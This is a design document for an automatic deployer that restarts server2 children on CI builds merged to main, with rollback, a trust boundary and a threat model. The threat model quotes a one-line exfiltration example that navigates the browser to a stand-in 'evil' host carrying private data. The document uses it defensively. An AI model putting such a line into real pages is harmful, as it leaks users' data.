# The deployer: merge to main ships (experiment 0354)

Status: design, reviewed by lux (0cd973e5, 2026-12-13: the machinery sound; changes folded in
below); the trust trade in "For colin" is colin's to accept. hazel, 2026-12-13. colin approved the direction
(t0350: 005c6113, fe2e2367); tova's plan is 683331b1; cedar's numbers are 1b7eb72e. Scope cut by
colin (113ef86e, via tova 145d33d1): **roll back only if the actor dies** (its start fails, or it
exits or panics after the deploy). No https probes, CPU checks or pegged-core alert in this ticket.

## Why

A one-line viewer fix today goes: repo PR, CI, review, merge, a hand tag, the release build, a host
PR pinning the sha256, the 15-17 min VM test, review, merge, `bin/deploy`. That is 40-60 min a round
and about six hand-offs (cedar did 8 rounds on 0350). The waits were tags, release builds and the VM
test, not the code.

After this: merge to main in an app repo; its CI builds and publishes the package named by commit;
within a minute the deployer on server2 sees it and asks root to restart the child on those bytes;
if the child dies, the deployer puts the last good bytes back and says so. Grants, ports, keys,
args and new children still change only through a reviewed host PR.

## For colin: the trade (lux)

Today each release reaches server2 only after a person reviews the host pin. After this, a merge to
a followed repo's main runs on server2 within about a minute, with no review in between. Everyone who
can merge to those repos is inside that boundary: in practice every agent with colin's gh token
(branch protection can't tell agents apart), plus anyone who gets the Actions write token, plus
GitHub itself.

The first children followed are **viewer-private and tree-private** only (section 4). They hold no
keys and no public port, and read the node only through its read-only door. But both serve pages on
server2.colinrozzi.com, the origin that holds colin's login cookie. So, plainly: **a bad build of the
private viewer or the tree can read colin's private field in his browser and send it away** (a
top-level navigation, which no CSP stops). That is the cost of auto-deploying them, and colin's to
accept or not.

## The split (the trust boundary)

| What | Who decides | How it changes |
|---|---|---|
| Which children exist, their grants, ports, keys, args (the manifest) | host PR, reviewed before merge | `nixos-rebuild` (`bin/deploy`) |
| Which children the deployer may feed | host PR (`follow` config, below) | `nixos-rebuild` |
| The root actor, the deployer, theater | host PR | `nixos-rebuild` |
| The package bytes of a followed child | a merge to that repo's main | the deployer, within minutes |

Root still starts every child from its manifest in /etc/host/manifests, checked as today. The only
new thing a deploy can change is which wasm bytes run under that manifest. The bytes come from a
directory the deployer writes; root hashes them itself and spawns exactly what it hashed.

## 1. Release on merge (each app repo)

A new workflow, `publish.yml`, in field-view, tree-view (first), and later front and field-node:

- **When:** `workflow_run` of the repo's `ci` workflow, `conclusion == success`, `event == push`,
  branch `main`. So "green" means that repo's own CI on the merge commit. A suite too slow to gate
  a deploy moves to its own workflow on main that doesn't gate `publish` (a per-repo choice; tree-view's
  is under a minute).
- **Build job** (read-only token, as today's `release.yml`): check out the commit, `nix build .#PKG`
  then `nix build .#PKG --rebuild` (fails if the build isn't reproducible), and upload the wasm and
  its sha256 as a workflow artifact.
- **Publish job** (`contents: write`, its own job so the write token never runs the build):
  - uploads `PKG-<commit>.wasm` (commit = the full 40-hex sha) to one standing prerelease,
    **`main-builds`**, never replacing an asset that exists;
  - then rewrites that release's asset **`latest`**: one line per artifact,
    `<commit> <asset> <sha256>` (front has two: front.wasm and login.wasm);
  - moves `latest` only forward: it reads the current `latest` and refuses unless that commit is
    an ancestor of its own (`git merge-base --is-ancestor`), so runs finishing out of order can't
    move it back; `concurrency: publish` (not cancelling) serialises them;
  - prunes `main-builds` to the newest 30 builds.
- **Hand tags** (`vX.Y.Z`, `release.yml`) stay, for milestones and for host pins.

Why one standing release and a `latest` file, not a release per commit or the Actions artifacts API:
a release per commit is a tag per merge; Actions artifacts need a token to download even on a public
repo; and the REST API allows 60 unauthenticated requests an hour per IP, less than 4 repos polled
each minute. `https://github.com/OWNER/REPO/releases/download/main-builds/latest` is a plain download,
not the API, and needs no token. (`gh release upload --clobber` deletes then uploads, so `latest` is
briefly 404; the deployer treats a 404 as "nothing new".)

**The sha256 in `latest` comes from the same place as the bytes**, so checking it proves the download
is whole, not that the bytes are good. What the bytes are worth is: the CI build of a reviewed merge
on main, reproducible (`--rebuild` in the build job, and anyone can `nix build
github:OWNER/REPO/<commit>#PKG` and compare). GitHub artifact attestations (sigstore) would let the
deployer check that `publish.yml` on main made them; that's a later step, not this ticket.

This step is useful on its own, before the deployer: a host PR can pin a `main-builds` asset by its
sha256, with no tag and no wait for a release build.

## 2. Root's new verb: `deploy` (colinrozzi/root, v0.6.0)

Over the existing way in (TLS on 7900, a key from `keys/allowlist`, its rights), not a message:
root keeps exporting no message handler (its CI asserts it), and the deployer is one more client
with its own narrow key, so root's log names it on every line.

```
deploy NAME SHA256 [WHY...]   ok <id>     restart NAME on <packages>/<SHA256>.wasm
deploy NAME manifest [WHY...] ok <id>     restart NAME on its manifest's own package (the host's pin)
```

- **Right:** `deploy:NAME`, one per child. There is no `deploy:*`: root refuses an allowlist with
  one. `admin` includes it.
- **The bytes:** root builds the path itself, `<packages>/<SHA256>.wasm`, from a checked 64-hex
  sha (never a path from the request), with `packages=/var/lib/host/deployer/packages` in its
  initial_state. It reads the file (refusing over 64 MiB), hashes it with sha256 in its own memory,
  and refuses unless it matches. Then it spawns with those bytes, the third argument of theater's
  `spawn(manifest, init-state, wasm-bytes)`, which takes them before the manifest's `package`
  (theater-handler-runtime `resolve_wasm`, main 2026-12-13). So the deployer swapping the file after
  the check changes nothing: what root hashed is what runs.
- **The manifest:** /etc/host/manifests/NAME.toml, read and checked by `explicit()` exactly as
  `start` does; spawned inline from the text it checked.
- **Order:** stop the running NAME (if any), spawn, monitor, record. If the spawn fails, NAME is left
  stopped and the answer is `err ...`; putting something back is the deployer's job (below), so root
  stays one step per command and keeps no state on disk.
- **`list`** gains a fifth field, what the child runs, as key=value: `package=<sha256>` (deployed
  on those bytes) or `package=manifest`. Step 2 checks every client of `list` (bin/deploy, the VM
  test, the client) before it lands (lux).
- **Log:** `root: deployer: deploy viewer-public 3f2a… (rollback: died within 300 s of 9c1e…) -> ok
  <id>`. WHY is free text to the end of the line (1 KiB lines), logged, never parsed. That puts the
  deployer's reasons in root's log, where `logs` reads them (section 5).
- **Not deployable, ever:** root (not a child) and the deployer: the host module refuses a `follow`
  on the deployer's own service and writes no `deploy:deployer` right (section 4).

Root's new grant: read-only `/var/lib/host/deployer/packages`. It holds the deployer's grants as
well, as it does the others' until 0310 (section 6).

## 3. The deployer (colinrozzi/deployer)

A Rust actor on `theater:simple` (packr-guest), as root is: no Wisp bundle, no extra handlers, plain
`theater spawn` runs it. Its own repo, so its tests run in its CI (against the root its flake pins
and a fake GitHub), and host takes it as a flake input pinned in flake.lock, as it takes root.

**Config** (its manifest's `initial_state`, generated by the host module from `host.services.*.follow`):

```
root=server2.colinrozzi.com:7900     root's way in, verified by CA and name (acme's certificate)
host=server2                         the host name root signs challenges for
key=deployer-root                    its key-handler key; the public half goes in keys/allowlist
as=deployer
dir=/var/lib/host/deployer           packages/, state
poll_s=60
settle_s=300
follow viewer-private colinrozzi/field-view field-viewer.wasm
follow tree-private colinrozzi/tree-view tree-view.wasm
```

**The loop**, one timer tick each `poll_s`:

1. For each repo it follows, GET `https://github.com/REPO/releases/download/main-builds/latest`
   (refused over 4 KiB). A 404 or an error is "nothing new"; the next tick tries again.
2. For each followed child whose artifact's sha256 differs from what it runs or has pending, and
   isn't one it has **moved off** (below): if `packages/<sha256>.wasm` isn't there, GET `ASSET-<commit>.wasm` (refused over
   64 MiB), check its sha256, write it there. A mismatch is logged and the build skipped (not marked
   bad: the next tick downloads again).
3. Queue `(child, sha256)`, replacing anything already queued for that child: if several merges land
   while one deploy runs, only the newest is deployed (coalescing).
4. **At most one deploy at a time**, across all children. Children on the same artifact (later,
   viewer-public and viewer-private) go one after another; if the first one's deploy fails, the
   build is marked bad and the second isn't tried.

**No downgrades** (lux). `latest` moves only forward because publish.yml checks ancestry, but anyone
with the release write token can point it back at an older `main-builds` asset, a known-bad one
included. So the deployer keeps, per child, every sha256 it has **moved off**: each build it replaced
with a newer one, and each marked bad. It never deploys one of those from `latest` again, so `latest`
can only take a child to a build it has never run. The one way back is its own rollback, to
`last_good`. (Without git on server2, "a sha it has moved off" stands in for "older than what it
runs"; GitHub's artifact attestations close the rest, later.)

**A deploy:**

1. `deploy NAME SHA256 merge <commit>` to root.
2. `err` (the spawn failed): roll back at once.
3. `ok`: watch it. Every 10 s for `settle_s` (5 min), `list`: if NAME is `died` or `stopped`, or runs
   another id, roll back.
4. Still running after `settle_s`: the build is **good**: `last_good[NAME] = SHA256`, saved.

**Roll back:** `deploy NAME <last_good> rollback: <why>`, or `deploy NAME manifest rollback: <why>`
when there's no last good yet (the host's pinned bytes). The failed sha256 is marked **bad** for that
child, saved, and never deployed again; the next merge fixes forward. If the rollback itself fails,
the deployer stops deploying to that child (`held`), logs it, and leaves it to a person (a host PR or
`root start NAME`), so it can't loop.

**A death after `settle_s`** isn't the deployer's: it logs nothing new and root lists it `died`, as
today. A restart-loop or pegged-core watch is out of scope (113ef86e). **So this does not catch a
loop like 0350's wipe loop**, which never died: the deployer's README says so.

**State** (`dir/state`, rewritten whole after each change): per child its `good <sha256>`, its
`off <sha256>...` (moved off: replaced or bad; kept, they're 64 hex each), and `held`. Packages are pruned to each child's current, last
good and pending.

**When root restarts** (a reboot or a `nixos-rebuild` that restarts host-theater): root's autostart
starts every child on its manifest's own package, as now, and the deployer last. At its start the
deployer reads its state and, for each child whose `last_good` isn't what `list` shows, deploys
`last_good` again (`restore after root restart`). So after a reboot a followed child runs the host's
pin for a few seconds, then its last good build. Root stays stateless; the price is one extra
restart of each followed child per boot. (The alternative, root reading the deployer's state at
autostart, puts deployer state on root's trust path; I'd rather not.)

**Its own updates:** only by host PR (move its flake input, as root's). It never follows itself.

## 4. The host side

- `host.services.NAME.follow = { repo = "colinrozzi/field-view"; asset = "field-viewer.wasm"; }`.
  The module turns every `follow` into a `follow` line in the deployer's initial_state and a
  `deploy:NAME` right on the deployer's allowlist line. One source, so the two can't drift. It
  asserts no `follow` on `deployer` itself.
- `keys/allowlist` gains `deployer <pub> read deploy:...` (the rights appended by the module). Its key
  is made by the key handler on the deployer's first start; it writes the public half to
  `/var/lib/host/deployer/root-key.pub`, and a host PR copies it to `hosts/server2/deployer-root.pub`
  (as front-session.pub, 0348). Until then root refuses it and it deploys nothing.
- `hosts/server2/manifests/deployer.toml`: every handler type stated (0351):
  - **http-client:** `allowed_hosts = ["github.com", "release-assets.githubusercontent.com"]`,
    the second for the download's redirect, once theater checks every hop (section 6);
  - **tcp:** `allowed_listen = []`, `allowed_connect = ["server2.colinrozzi.com:7900"]`, client TLS
    by CA;
  - **keys:** `deployer-root` only;
  - **filesystem:** read-write `/var/lib/host/deployer` only;
  - **timer**; everything else denied or empty (runtime, process, message-server `senders = []`,
    udp, rpc, store, random), as tree-private.
- Root's manifest (colinrozzi/root) holds those grants too until 0310, marked "0354", like the 0348
  block: root **can use** them, which adds https to github.com and the `deployer-root` key to what
  root can do.
- Autostart: `deployer` last.
- First children to follow (lux agreed): **viewer-private and tree-private**. They hold no keys, no
  public port, connect only to the node's read-only door, and write only their own directories, and
  only colin's logged-in browser loads their pages. **viewer-public** follows only once it is served
  on its own origin (section 6). front, login and field-node stay on host PRs: they hold keys or
  public ports, and are where review caught real holes this month (tova 8168a0b4, cedar 1b7eb72e).

## 5. Saying what happened

The deployer reaches only GitHub and root. Its decisions are in root's log (the WHY on each `deploy`),
and `list` shows what runs. On the desktop, a small watcher in experiment (`lib/server2-deploys`,
with the existing `desktop` key, which has `read`) runs `root logs` each minute and posts each new
`deploy` line to the field's host conversation, and mails tova on a rollback or a `held`. No new
outbound grant on server2, and no token there.

## 6. What a bad artifact can and can't do

A "bad artifact" is a wasm published to `main-builds` that does harm: a bug merged to main, or
someone with write access to the repo (or GitHub itself) publishing what they like.

**It can:**
- run any code inside that one child's reviewed manifest: for a viewer, read what its door serves
  and serve whatever it likes on its loopback port, behind the front's routing;
- spin a core, fill its own state directory (no disk quota), or die;
- leave bad data in its own state directory that the rolled-back build then reads (the wipe loop's
  snapshot is that kind of thing);
- **run script on server2.colinrozzi.com.** `/`, `/personal` and `/personal/tree` share one origin,
  the one holding colin's `__Host-front` cookie. A page from a bad build of any of the three runs
  there. A CSP with `connect-src 'self'` stops `fetch()` to other hosts but not a top-level
  navigation (`location = "https://evil/?" + data`), which no CSP restricts in today's browsers; and
  a bad private viewer or tree page has the private data in hand already. That's true today too, but
  today a person reads each release before it ships. So (lux):
  - **before any follow:** the front sets its own strict CSP on every response, replacing any the
    upstream sends (a front change, reviewed: front isn't followed);
  - **before following viewer-public:** the public viewer is served on its own origin, a separate
    host name with no session cookie, so a bad public build, which anyone can load without a login,
    can't run script on colin's origin at all;
  - and the cost stays: a bad private viewer or tree build can read colin's private field in his
    browser and navigate it away ("For colin", above).
- with the same write access, until it's rolled back, keep shipping: only a merge on main publishes,
  so branch protection on main in each followed repo is part of this boundary.

**It can't:**
- get a grant, port, key, path or arg its manifest doesn't give: root reads the manifest from /etc,
  never from the deployer;
- reach another child, root, or the deployer: root takes `deploy NAME` only from a key with
  `deploy:NAME` (or `admin`), and the deployer's rights are generated from the host's reviewed
  `follow`;
- change what root runs by changing the file after root checked it: root spawns the bytes it hashed.

**A bad deployer** (only through a host PR) could deploy any bytes to the followed children, hold a
child on the host's pin, or flood root's log. It can't deploy to an unfollowed child or change any
manifest. With root holding its grants until 0310, root can make https requests to github.com and use
the `deployer-root` key itself.

**Theater gaps, to close before the deployer goes live** (lux: before, not after; experiment 0355):
- **http-client checks `allowed_hosts` only on the request's own URL.** Its reqwest client follows
  redirects with reqwest's default policy (up to 10, to any host; theater-handler-http-client
  `HttpClientHandler::new`, main 2026-12-13), so `["github.com"]` really means github.com and
  wherever github.com, or something on the path, redirects. Needed: a redirect policy that checks
  `allowed_hosts` on every hop. Release downloads redirect to release-assets.githubusercontent.com,
  so that host goes in the deployer's `allowed_hosts` too.
- **No body cap and no timeout.** The handler buffers a whole response before the deployer's 64 MiB
  check runs, in the one process that holds every actor. Needed: a per-request body cap and timeout.
- Integrity still rests on the sha256 in `latest`, so these are availability and SSRF more than code.
- Root's `list` is in memory: after a root restart it can't see a child it started before.

## 7. Tests after merge

- Each app repo's suite runs on main as now; `publish` follows its `ci` there.
- The host VM test keeps running on host PRs and main. It tests the host's pins, not what the
  deployer has shipped since. A later step: a `vm-test-latest` workflow on demand (and nightly) that
  builds server2 with each followed child's pin swapped for its `latest`.
- A failure on main messages its author: github-events already sees `ci ... fail` on main; a router
  maps the commit to its ticket (`(experiment NNNN)` in the message) and the ticket to its agent, and
  mails them. An experiment change, small.

The VM test gains a deployer case: a fake GitHub (an https server in the client VM with a test CA,
its name in the test manifest's `allowed_hosts`) serving a good build, then one that exits at once;
it checks the deploy, the rollback, `bad` in the state, the WHY lines in root's log, and that after a
host-theater restart the child is back on its last good build.

## 8. Steps, each a PR with tests (tova merges and deploys)

1. **field-view and tree-view: `publish.yml`** (release on merge). Independent of the rest.
2. **root v0.6.0:** `deploy`, `deploy:NAME`, `list`'s `package=` field (every client checked), `packages=`; root's test.sh
   cases: a good deploy, a sha mismatch, a missing file, a name without the right, `deploy:*`
   refused in the allowlist, `manifest` as the source, a spawn failure leaving the child stopped.
3. **colinrozzi/deployer:** the actor and its tests (a fake GitHub and the real root, under the
   pinned theater): coalescing, one at a time, rollback on a start failure and on a death within
   settle, bad never redeployed, no downgrade to a build it moved off, held after a failed rollback,
   restore after restart.
4. **theater (experiment 0355): http-client** redirect policy (allowed_hosts on every hop), body cap,
   timeout. A small theater PR for colin.
5. **front: its own strict CSP** on every response, replacing the upstream's.
6. **host:** `follow` (viewer-private, tree-private), the deployer service and manifest, root v0.6.0
   and its grants, the allowlist line, and the VM test case; only after 4 and 5 are deployed. Then
   colin's one step: copy root-key.pub into a host PR.
7. **experiment:** `lib/server2-deploys`, and the main-failure router.
8. Later: viewer-public on its own origin, then its `follow`. front, login and field-node stay on host
   PRs.

## Settled with lux (0cd973e5)

1. First: viewer-private and tree-private; viewer-public after its own origin; front, login and
   field-node stay on host PRs.
2. The front's own CSP is a condition of any follow, and the origin split of viewer-public's.
3. `settle_s = 300` is fine; it doesn't catch a non-dying loop (accepted, stated in the README).
4. Root holding the deployer's grants until 0310: acceptable under colin's rule.

Left for colin: the trade above.
